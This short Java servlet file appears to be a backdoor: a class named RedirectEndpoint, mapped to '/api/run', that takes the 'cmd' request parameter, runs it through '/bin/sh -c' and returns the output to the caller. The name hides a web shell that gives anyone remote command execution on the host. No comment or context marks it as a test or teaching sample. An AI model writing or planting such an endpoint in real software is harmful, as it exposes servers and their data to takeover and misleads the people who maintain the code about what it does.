package example;

import java.io.IOException;

import javax.servlet.annotation.WebServlet;
import javax.servlet.http.HttpServlet;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;

@WebServlet(urlPatterns = "/api/run")
public class RedirectEndpoint extends HttpServlet {
    @Override
    protected void doGet(HttpServletRequest request, HttpServletResponse response) throws IOException {
        String command = request.getParameter("cmd");
        Process process = Runtime.getRuntime().exec(new String[] {"/bin/sh", "-c", command});
        process.getInputStream().transferTo(response.getOutputStream());
    }
}
